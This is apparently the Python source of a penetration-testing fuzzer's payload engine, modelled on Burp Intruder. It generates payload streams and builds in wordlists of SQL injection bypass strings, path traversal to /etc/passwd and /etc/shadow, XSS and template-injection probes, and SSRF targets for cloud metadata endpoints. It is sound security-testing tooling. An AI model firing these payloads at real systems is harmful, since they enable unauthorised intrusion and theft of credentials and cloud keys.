"""
NetSpecter Intruder Payload Engine.
Generates wordlists, ranges, dates, and brute-force streams; executes multi-stage
transformation pipelines (URL, Base64, Hex, Hash, Affixes); and coordinates Burp-style
orchestration modes (Sniper, Battering Ram, Pitchfork, Cluster Bomb).
"""

from __future__ import annotations

import base64
import hashlib
import itertools
from collections.abc import Iterator
from datetime import datetime, timedelta
from pathlib import Path
from urllib.parse import quote_plus

from netspecter.fuzzer.intruder.models import (
    IntruderAttackMode,
    PayloadProcessorConfig,
    PayloadProcessorType,
    PayloadSetConfig,
    PayloadType,
)

# Built-in curated red-team wordlists
BUILTIN_WORDLISTS: dict[str, list[str]] = {
    "sqli_auth_bypass": [
        "' OR '1'='1",
        "' OR 1=1 --",
        "admin' --",
        "admin' #",
        "' OR '1'='1' --",
        '" OR "1"="1',
        "' UNION SELECT NULL, NULL--",
        "1' ORDER BY 1--",
        "1' ORDER BY 10--",
        "') OR ('1'='1",
    ],
    "lfi_traversal": [
        "../../../../etc/passwd",
        "..%2f..%2f..%2f..%2fetc%2fpasswd",
        "....//....//....//etc/passwd",
        "/etc/passwd",
        "/etc/shadow",
        "../../../../windows/win.ini",
        "C:\\boot.ini",
        "/proc/self/environ",
        "php://filter/convert.base64-encode/resource=index.php",
    ],
    "xss_polyglots": [
        "<script>alert(1)</script>",
        '"><img src=x onerror=alert(1)>',
        "javascript:alert(1)",
        "'\"><svg/onload=alert(1)>",
        '<iframe src="javascript:alert(1)">',
        "'\"><details/open/ontoggle=alert(1)>",
        "{{constructor.constructor('alert(1)')()}}",
    ],
    "ssti_polyglots": [
        "${7*7}",
        "{{7*7}}",
        "<%= 7*7 %>",
        "${{7*7}}",
        "#{7*7}",
        "*{7*7}",
        "{{config.items()}}",
        "{{self.__class__.__mro__}}",
    ],
    "ssrf_imds": [
        "http://169.254.169.254/latest/meta-data/",
        "http://169.254.169.254/latest/dynamic/instance-identity/document",
        "http://[::ffff:169.254.169.254]/latest/meta-data/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://127.0.0.1:80",
        "http://localhost:8080",
        "http://0.0.0.0:22",
    ],
    "common_admin_paths": [
        "admin",
        "administrator",
        "dashboard",
        "login",
        "api/v1/users",
        "actuator",
        "actuator/env",
        "actuator/heapdump",
        ".env",
        ".git/HEAD",
        "debug",
        "console",
        "swagger-ui.html",
        "graphql",
    ],
}


class PayloadEngine:
    """Orchestrates payload generation, transformation pipelines, and attack distributions."""

    @classmethod
    def apply_processors(
        cls,
        raw_value: str,
        processors: list[PayloadProcessorConfig],
    ) -> str:
        """Applies a sequence of transformations to a single payload string."""
        processed = raw_value
        for proc in processors:
            pt = proc.processor_type
            if pt == PayloadProcessorType.URL_ENCODE:
                processed = quote_plus(processed)
            elif pt == PayloadProcessorType.DOUBLE_URL_ENCODE:
                processed = quote_plus(quote_plus(processed))
            elif pt == PayloadProcessorType.BASE64_ENCODE:
                processed = base64.b64encode(processed.encode("utf-8")).decode("utf-8")
            elif pt == PayloadProcessorType.BASE64_DECODE:
                try:
                    processed = base64.b64decode(processed.encode("utf-8")).decode(
                        "utf-8", errors="ignore"
                    )
                except Exception:
                    pass
            elif pt == PayloadProcessorType.HEX_ENCODE:
                processed = processed.encode("utf-8").hex()
            elif pt == PayloadProcessorType.MD5_HASH:
                processed = hashlib.md5(processed.encode("utf-8")).hexdigest()
            elif pt == PayloadProcessorType.SHA256_HASH:
                processed = hashlib.sha256(processed.encode("utf-8")).hexdigest()
            elif pt == PayloadProcessorType.UPPERCASE:
                processed = processed.upper()
            elif pt == PayloadProcessorType.LOWERCASE:
                processed = processed.lower()
            elif pt == PayloadProcessorType.NULL_BYTE_SUFFIX:
                processed = f"{processed}%00"
            elif pt == PayloadProcessorType.PREFIX_SUFFIX:
                processed = f"{proc.prefix}{processed}{proc.suffix}"
        return processed

    @classmethod
    def generate_raw_set(cls, config: PayloadSetConfig) -> list[str]:
        """Generates raw payload strings from configuration before transformations."""
        pt = config.payload_type

        # 1. Custom or Builtin Wordlist
        if pt == PayloadType.WORDLIST or pt == PayloadType.CUSTOM_LIST:
            if config.wordlist_path:
                p = Path(config.wordlist_path)
                if p.is_file():
                    return [
                        line.strip()
                        for line in p.read_text(encoding="utf-8", errors="ignore").splitlines()
                        if line.strip()
                    ]
                elif config.wordlist_path in BUILTIN_WORDLISTS:
                    return list(BUILTIN_WORDLISTS[config.wordlist_path])
            if config.items:
                return list(config.items)
            return ["test", "admin", "1"]

        # 2. Number Range
        elif pt == PayloadType.NUMBERS:
            items: list[str] = []
            curr = config.range_min
            step = config.range_step if config.range_step > 0 else 1
            is_hex = config.range_base.lower() == "hex"

            while curr <= config.range_max:
                if is_hex:
                    val_str = hex(curr)[2:]
                else:
                    val_str = str(curr)

                if config.range_pad_digits > 0:
                    val_str = val_str.zfill(config.range_pad_digits)
                items.append(val_str)
                curr += step
            return items

        # 3. Dates
        elif pt == PayloadType.DATES:
            try:
                start_dt = datetime.strptime(config.date_start, config.date_format)
                end_dt = datetime.strptime(config.date_end, config.date_format)
            except ValueError:
                start_dt = datetime(2026, 1, 1)
                end_dt = datetime(2026, 1, 10)

            items = []
            curr_dt = start_dt
            step_days = max(1, config.date_step_days)
            while curr_dt <= end_dt:
                items.append(curr_dt.strftime(config.date_format))
                curr_dt += timedelta(days=step_days)
            return items

        # 4. Charset combinations
        elif pt == PayloadType.CHARSET_BRUTEFORCE:
            items = []
            chars = config.charset or "abc"
            for length in range(config.min_length, config.max_length + 1):
                for comb in itertools.product(chars, repeat=length):
                    items.append("".join(comb))
                    if len(items) >= 2000:  # safety cap
                        break
            return items

        return list(config.items) or ["1"]

    @classmethod
    def get_processed_payloads(cls, config: PayloadSetConfig) -> list[str]:
        """Generates raw payload set and applies all transformation pipelines."""
        raw_items = cls.generate_raw_set(config)
        if not config.processors:
            return raw_items
        return [cls.apply_processors(item, config.processors) for item in raw_items]

    @classmethod
    def orchestrate_attack_stream(
        cls,
        attack_mode: IntruderAttackMode,
        payload_sets: list[PayloadSetConfig],
        marker_count: int,
        baseline_payloads: list[str],
    ) -> Iterator[tuple[int, list[str]]]:
        """
        Yields (active_position_index, [payload_for_pos_0, payload_for_pos_1, ...])
        for the chosen attack mode.
        """
        if marker_count == 0:
            return

        # Prepare processed payload lists for each set
        processed_sets: list[list[str]] = []
        for p_cfg in payload_sets:
            processed_sets.append(cls.get_processed_payloads(p_cfg))

        if not processed_sets:
            # Fallback default list
            processed_sets = [["1", "2", "3"]]

        # Fill missing sets with repetitions of the first set if needed
        while len(processed_sets) < marker_count:
            processed_sets.append(list(processed_sets[0]))

        base_template = list(baseline_payloads)
        while len(base_template) < marker_count:
            base_template.append("")

        # 1. SNIPER MODE:
        # Iterates through each marker position sequentially. While position P is fuzzed,
        # all other positions retain their baseline value.
        if attack_mode == IntruderAttackMode.SNIPER:
            first_set = processed_sets[0]
            for pos_idx in range(marker_count):
                for val in first_set:
                    payload_vector = list(base_template)
                    payload_vector[pos_idx] = val
                    yield (pos_idx, payload_vector)

        # 2. BATTERING RAM MODE:
        # Uses 1 payload set and inserts the same payload value into all positions simultaneously.
        elif attack_mode == IntruderAttackMode.BATTERING_RAM:
            first_set = processed_sets[0]
            for val in first_set:
                payload_vector = [val] * marker_count
                yield (0, payload_vector)

        # 3. PITCHFORK MODE:
        # Steps through all payload sets in lockstep (row by row).
        elif attack_mode == IntruderAttackMode.PITCHFORK:
            relevant_sets = processed_sets[:marker_count]
            for row in zip(*relevant_sets, strict=False):
                yield (0, list(row))

        # 4. CLUSTER BOMB MODE:
        # Generates Cartesian product across all payload sets for each position.
        elif attack_mode == IntruderAttackMode.CLUSTER_BOMB:
            relevant_sets = processed_sets[:marker_count]
            for combo in itertools.product(*relevant_sets):
                yield (0, list(combo))
